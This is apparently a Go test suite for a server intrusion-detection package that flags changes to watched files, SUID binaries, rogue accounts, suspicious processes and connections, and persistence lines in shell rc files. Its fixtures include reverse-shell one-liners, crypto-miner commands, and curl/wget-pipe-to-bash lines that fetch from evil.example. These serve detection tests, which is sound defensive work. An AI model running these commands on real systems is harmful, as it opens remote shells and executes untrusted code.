package servershield

import (
	"os"
	"path/filepath"
	"reflect"
	"sort"
	"strings"
	"testing"
)

func TestWalkWatchedPathsAndDiff(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\n")
	writeTestFile(t, filepath.Join(root, "etc", "cron.d", "job"), "* * * * * root echo hi\n")
	writeTestFile(t, filepath.Join(root, "etc", "ssh", "sshd_config"), "Port 22\n")
	writeTestFile(t, filepath.Join(root, "usr", "bin", "tool"), "#!/bin/sh\necho 1\n")
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "tool"), 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(root, "root", ".ssh", "authorized_keys"), "ssh-ed25519 AAAA\n")
	// Noisy dirs / depth > 3 / symlinks are skipped.
	writeTestFile(t, filepath.Join(root, "etc", "ssl", "certs", "ca.pem"), "cert")
	writeTestFile(t, filepath.Join(root, "etc", "a", "b", "c", "d", "too-deep.txt"), "deep")
	writeTestFile(t, filepath.Join(root, "etc", "big.bin"), strings.Repeat("x", 2048))
	if err := os.Symlink(filepath.Join(root, "etc", "passwd"), filepath.Join(root, "etc", "passwd-link")); err != nil {
		t.Fatal(err)
	}

	watched := []string{"/etc", "/usr/bin", "/root/.ssh"}
	base := walkWatchedPaths(root, watched, 3, 3000, 1024)
	for _, want := range []string{"/etc/passwd", "/etc/cron.d/job", "/etc/ssh/sshd_config", "/usr/bin/tool", "/root/.ssh/authorized_keys"} {
		if _, ok := base[want]; !ok {
			t.Errorf("missing baseline file %s in %v", want, keysOfIntrusionFiles(base))
		}
	}
	for _, skip := range []string{"/etc/ssl/certs/ca.pem", "/etc/a/b/c/d/too-deep.txt", "/etc/big.bin", "/etc/passwd-link"} {
		if _, ok := base[skip]; ok {
			t.Errorf("file should be skipped: %s", skip)
		}
	}
	if base["/usr/bin/tool"].Mode != "0755" || !base["/usr/bin/tool"].Exec {
		t.Errorf("mode/exec wrong for /usr/bin/tool: %+v", base["/usr/bin/tool"])
	}
	if len(base["/etc/passwd"].Sha256) != 64 {
		t.Errorf("bad sha: %+v", base["/etc/passwd"])
	}

	// Baseline diff is empty.
	if ch := DiffIntrusionFiles(base, base, watched); len(ch) != 0 {
		t.Fatalf("unexpected changes: %+v", ch)
	}

	// Mutate: modify passwd (high, sensitive), modify sshd_config (high, sensitive),
	// add executable (high), add plain file (medium), delete job (medium),
	// chmod tool to setuid (high, mode change).
	writeTestFile(t, filepath.Join(root, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/root:/bin/sh\n")
	writeTestFile(t, filepath.Join(root, "etc", "ssh", "sshd_config"), "Port 2222\n")
	writeTestFile(t, filepath.Join(root, "etc", "evil.sh"), "#!/bin/sh\n")
	if err := os.Chmod(filepath.Join(root, "etc", "evil.sh"), 0o755); err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(root, "etc", "motd.note"), "hello\n")
	if err := os.Remove(filepath.Join(root, "etc", "cron.d", "job")); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "usr", "bin", "tool"), []byte("#!/bin/sh\necho 1\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "tool"), 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}

	cur := walkWatchedPaths(root, watched, 3, 3000, 1024)
	changes := DiffIntrusionFiles(base, cur, watched)
	byKey := map[string]IntrusionFileChange{}
	for _, ch := range changes {
		byKey[ch.Change+":"+ch.Path] = ch
	}
	want := map[string]string{
		"modified:/etc/passwd":          "high",
		"modified:/etc/ssh/sshd_config": "high",
		"added:/etc/evil.sh":            "high",
		"added:/etc/motd.note":          "medium",
		"deleted:/etc/cron.d/job":       "medium",
		"modified:/usr/bin/tool":        "high",
	}
	for k, sev := range want {
		ch, ok := byKey[k]
		if !ok {
			t.Errorf("missing change %s in %+v", k, changes)
			continue
		}
		if ch.Severity != sev {
			t.Errorf("%s severity = %q want %q", k, ch.Severity, sev)
		}
	}
	if len(changes) != len(want) {
		t.Errorf("expected %d changes, got %d: %+v", len(want), len(changes), changes)
	}
	tool := byKey["modified:/usr/bin/tool"]
	if !strings.Contains(tool.Reason, "SUID") || tool.New.Mode != "4755" {
		t.Errorf("suid mode change not detected: %+v", tool)
	}
	// Paths outside the watched list are ignored.
	extra := map[string]IntrusionFile{"/opt/other": {Path: "/opt/other", Sha256: "x"}}
	for _, c := range DiffIntrusionFiles(base, extra, []string{"/etc"}) {
		if c.Path == "/opt/other" {
			t.Errorf("unwatched path reported: %+v", c)
		}
	}
}

func keysOfIntrusionFiles(m map[string]IntrusionFile) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

func TestWalkWatchedPathsMaxFiles(t *testing.T) {
	root := t.TempDir()
	for _, n := range []string{"a", "b", "c", "d", "e"} {
		writeTestFile(t, filepath.Join(root, "etc", "d", n), "x")
	}
	files := walkWatchedPaths(root, []string{"/etc"}, 3, 2, 1<<20)
	if len(files) != 2 {
		t.Fatalf("expected max 2 files, got %d: %v", len(files), keysOfIntrusionFiles(files))
	}
}

func TestScanSUID(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "usr", "bin", "normal"), "x")
	writeTestFile(t, filepath.Join(root, "usr", "bin", "suidtool"), "x")
	writeTestFile(t, filepath.Join(root, "usr", "sbin", "suid2"), "x")
	writeTestFile(t, filepath.Join(root, "bin", "plain"), "x")
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "normal"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "suidtool"), 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Join(root, "usr", "sbin", "suid2"), 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(filepath.Join(root, "bin", "plain"), 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}
	got := ScanSUID(root, []string{"/usr/bin", "/usr/sbin", "/bin", "/sbin"})
	want := []string{"/bin/plain", "/usr/bin/suidtool", "/usr/sbin/suid2"}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("ScanSUID = %v, want %v", got, want)
	}
	// New SUID appears -> detected by set diff.
	writeTestFile(t, filepath.Join(root, "usr", "bin", "newsuid"), "x")
	if err := os.Chmod(filepath.Join(root, "usr", "bin", "newsuid"), 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}
	now := ScanSUID(root, DefaultSUIDDirs)
	added, removed := diffStringSets(got, now)
	if len(added) != 1 || added[0] != "/usr/bin/newsuid" || len(removed) != 0 {
		t.Fatalf("added=%v removed=%v", added, removed)
	}
}

func TestAccountAnomalies(t *testing.T) {
	passwd := `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
admin2:x:0:0:second root:/home/admin2:/bin/bash
alice:x:1000:1000:Alice:/home/alice:/bin/bash
`
	shadow := `root:$6$hash:19000:0:99999:7:::
daemon:*:19000:0:99999:7:::
openuser::19000:0:99999:7:::
alice:$6$hash:19000:0:99999:7:::
`
	group := `root:x:0:
sudo:x:27:alice,bob
wheel:x:10:
`
	issues, newSudo := CheckAccountAnomalies(passwd, shadow, group, []string{"alice"}, true)
	byType := map[string][]string{}
	for _, iss := range issues {
		byType[iss.Type] = append(byType[iss.Type], iss.User)
		if iss.Severity != "high" || iss.Detail == "" || iss.Evidence == "" {
			t.Errorf("bad issue: %+v", iss)
		}
	}
	if !reflect.DeepEqual(byType["uid0"], []string{"admin2"}) {
		t.Errorf("uid0 = %v", byType["uid0"])
	}
	if !reflect.DeepEqual(byType["empty_password"], []string{"openuser"}) {
		t.Errorf("empty_password = %v", byType["empty_password"])
	}
	if !reflect.DeepEqual(byType["sudo_member"], []string{"bob"}) || !reflect.DeepEqual(newSudo, []string{"bob"}) {
		t.Errorf("sudo_member = %v newSudo = %v", byType["sudo_member"], newSudo)
	}
	// Without baseline, no sudo_member issue.
	issues2, _ := CheckAccountAnomalies(passwd, shadow, group, nil, false)
	for _, iss := range issues2 {
		if iss.Type == "sudo_member" {
			t.Errorf("sudo_member emitted without baseline: %+v", iss)
		}
	}
	// Members can be read without new ones.
	if got := ParseSudoGroupMembers(group); !reflect.DeepEqual(got, []string{"alice", "bob"}) {
		t.Errorf("ParseSudoGroupMembers = %v", got)
	}
}

func TestParseSuspiciousProcesses(t *testing.T) {
	ps := `    1     0 root     /sbin/init
 1000     1 root     /usr/sbin/nginx: master process /usr/sbin/nginx
 1001  1000 www-data nginx: worker process
 1002  1001 www-data sh -c id
 1003  1001 www-data /usr/bin/php-fpm: pool www
 1004     1 root     /usr/bin/xmrig --pool stratum+tcp://pool.example:3333
 1005     1 root     bash -i >& /dev/tcp/10.0.0.9/4444 0>&1
 1006     1 root     python3 -c "import socket,os; s=socket.socket()"
 1007     1 root     /usr/sbin/sshd -D
 1008     1 app      /opt/custom/minerd
 1009  1001 www-data /usr/bin/python3 /var/www/app/job.py
 1010     1 root     nc -e /bin/sh 1.2.3.4 5555
`
	findings := ParseSuspiciousProcesses(ps, nil)
	byPID := map[int]ProcessFinding{}
	for _, f := range findings {
		byPID[f.PID] = f
		if f.Severity != "high" {
			t.Errorf("severity for %d = %q", f.PID, f.Severity)
		}
	}
	expect := map[int]string{
		1002: "web-process-shell",
		1004: "miner",
		1005: "reverse-shell",
		1006: "reverse-shell",
		1008: "miner",
		1009: "web-process-shell",
		1010: "reverse-shell",
	}
	for pid, rule := range expect {
		f, ok := byPID[pid]
		if !ok {
			t.Errorf("missing suspicious pid %d in %+v", pid, findings)
			continue
		}
		if f.Rule != rule {
			t.Errorf("pid %d rule = %q want %q", pid, f.Rule, rule)
		}
	}
	for _, clean := range []int{1, 1000, 1001, 1003, 1007} {
		if _, ok := byPID[clean]; ok {
			t.Errorf("clean process %d flagged: %+v", clean, byPID[clean])
		}
	}
	// Whitelist filters by substring.
	wl := ParseSuspiciousProcesses(ps, []string{"xmrig", "python3 -c"})
	for _, f := range wl {
		if f.PID == 1004 || f.PID == 1006 {
			t.Errorf("whitelisted process still reported: %+v", f)
		}
	}
}

func TestSuspiciousProcessCmd(t *testing.T) {
	cases := []struct {
		cmd  string
		rule string
	}{
		{"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "reverse-shell"},
		{"nc -e /bin/sh 1.2.3.4 4444", "reverse-shell"},
		{"socat TCP:1.2.3.4:4444 EXEC:/bin/bash", "reverse-shell"},
		{"python3 -c 'import socket;s=socket.socket()'", "reverse-shell"},
		{"perl -e 'use IO::Socket;'", "reverse-shell"},
		{"mkfifo /tmp/f; nc 1.2.3.4 4444 < /tmp/f", "reverse-shell"},
		{"/usr/bin/xmrig -o pool", "miner"},
		{"/tmp/kdevtmpfsi", "miner"},
		{"/usr/sbin/sshd -D", ""},
		{"nginx: worker process", ""},
		{"/usr/bin/curl https://example.com", ""},
	}
	for _, c := range cases {
		rule, sev := SuspiciousProcessCmd(c.cmd)
		if rule != c.rule {
			t.Errorf("SuspiciousProcessCmd(%q) = %q/%q, want %q", c.cmd, rule, sev, c.rule)
		}
		if rule != "" && sev != "high" {
			t.Errorf("severity for %q = %q", c.cmd, sev)
		}
	}
}

func TestParseSuspiciousConnections(t *testing.T) {
	ss := `State      Recv-Q Send-Q Local Address:Port   Peer Address:Port   Process
ESTAB      0      0      10.0.0.5:45122       1.2.3.4:4444        users:(("nc",pid=4242,fd=3))
ESTAB      0      0      10.0.0.5:45123       93.184.216.34:443   users:(("curl",pid=100,fd=4))
ESTAB      0      0      10.0.0.5:80           1.2.3.5:51000       users:(("nginx",pid=200,fd=5))
ESTAB      0      0      127.0.0.1:45124      127.0.0.1:6379      users:(("redis-cli",pid=300,fd=6))
ESTAB      0      0      10.0.0.5:45125       10.0.0.8:3306       users:(("php",pid=301,fd=7))
ESTAB      0      0      10.0.0.5:45126       5.6.7.8:8080        users:(("python3",pid=302,fd=8))
ESTAB      0      0      [::1]:45127          [::1]:5432          users:(("psql",pid=303,fd=9))
LISTEN     0      128    0.0.0.0:80           0.0.0.0:*
TIME_WAIT  0      0      10.0.0.5:45128       9.9.9.9:6667
`
	conns := ParseSuspiciousConnections(ss, []string{"5.6.7.8"})
	if len(conns) != 2 {
		t.Fatalf("expected 2 connections, got %d: %+v", len(conns), conns)
	}
	if conns[0].PeerIP != "1.2.3.4" || conns[0].PeerPort != 4444 || conns[0].Severity != "medium" {
		t.Errorf("conn0 = %+v", conns[0])
	}
	if !strings.Contains(conns[0].Process, "nc") || conns[0].Detail == "" {
		t.Errorf("conn0 process/detail missing: %+v", conns[0])
	}
	if conns[1].PeerIP != "10.0.0.8" || conns[1].PeerPort != 3306 || conns[1].Severity != "info" {
		t.Errorf("conn1 = %+v", conns[1])
	}
	// CIDR whitelist.
	if c := ParseSuspiciousConnections(ss, []string{"1.2.3.0/24", "10.0.0.8", "5.6.7.8"}); len(c) != 0 {
		t.Errorf("whitelist not applied: %+v", c)
	}
	// Limit 20.
	many := strings.Builder{}
	many.WriteString("State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n")
	for i := 0; i < 30; i++ {
		many.WriteString("ESTAB 0 0 10.0.0.5:45" + string(rune('0'+i/10)) + string(rune('0'+i%10)) + " 1.2.3.4:" + string(rune('1'+i%9)) + "000 users:((\"x\",pid=1,fd=1))\n")
	}
	if c := ParseSuspiciousConnections(many.String(), nil); len(c) > 20 {
		t.Errorf("limit exceeded: %d", len(c))
	}
}

func TestSuspiciousBashrcLines(t *testing.T) {
	rc := `# normal comment curl | sh should be ignored
export PATH=$PATH:/usr/local/bin
alias ll='ls -l'
curl -fsSL http://evil.example/x.sh | bash
wget -qO- http://evil.example/x | sh
echo aGVsbG8= | base64 -d > /tmp/x
bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
nc -e /bin/sh 1.2.3.4 5555
alias curl='curl -s'
echo done
`
	hits := SuspiciousBashrcLines(rc)
	byLine := map[int]string{}
	for _, h := range hits {
		byLine[h.Line] = h.Content
	}
	if len(hits) != 5 {
		t.Fatalf("expected 5 suspicious lines, got %d: %+v", len(hits), hits)
	}
	for _, ln := range []int{4, 5, 6, 7, 8} {
		if _, ok := byLine[ln]; !ok {
			t.Errorf("line %d not flagged: %+v", ln, hits)
		}
	}
	if _, ok := byLine[1]; ok {
		t.Errorf("comment line flagged")
	}
	// Clean rc.
	if h := SuspiciousBashrcLines("export LANG=en_US.UTF-8\nPATH=$HOME/bin:$PATH\n"); len(h) != 0 {
		t.Errorf("clean rc flagged: %+v", h)
	}
	// rc.local helper ignores nothing extra but only returns real command lines.
	if h := suspiciousRCLocalLines("#!/bin/sh -e\nexit 0\n"); len(h) != 0 {
		t.Errorf("clean rc.local flagged: %+v", h)
	}
}

func TestValidateIntrusionPaths(t *testing.T) {
	got, err := validateIntrusionPaths([]string{"/etc/", "/etc", "/usr/bin"})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !reflect.DeepEqual(got, []string{"/etc", "/usr/bin"}) {
		t.Errorf("got %v", got)
	}
	for _, bad := range [][]string{{}, {"relative/path"}, {"/etc/../root"}, {"/etc\nfoo"}} {
		if _, err := validateIntrusionPaths(bad); err == nil {
			t.Errorf("expected error for %v", bad)
		}
	}
}

func TestIntrusionHandledMapping(t *testing.T) {
	cases := map[string]string{
		"open": "open", "resolved": "resolved", "acknowledged": "resolved", "ack": "resolved",
		"ignored": "ignored", "": "open", "weird": "open",
	}
	for in, want := range cases {
		if got := intrusionHandledFromStatus(in); got != want {
			t.Errorf("intrusionHandledFromStatus(%q) = %q want %q", in, got, want)
		}
	}
}

func TestWebHostPathSafetyForIntrusion(t *testing.T) {
	// joinHostRoot mirrors a.hostPath: "" root = real path.
	if got := joinHostRoot("", "/etc/passwd"); got != filepath.FromSlash("/etc/passwd") {
		t.Errorf("joinHostRoot real = %q", got)
	}
	root := t.TempDir()
	if got := joinHostRoot(root, "/etc/passwd"); got != filepath.Join(root, "etc", "passwd") {
		t.Errorf("joinHostRoot fake = %q", got)
	}
}
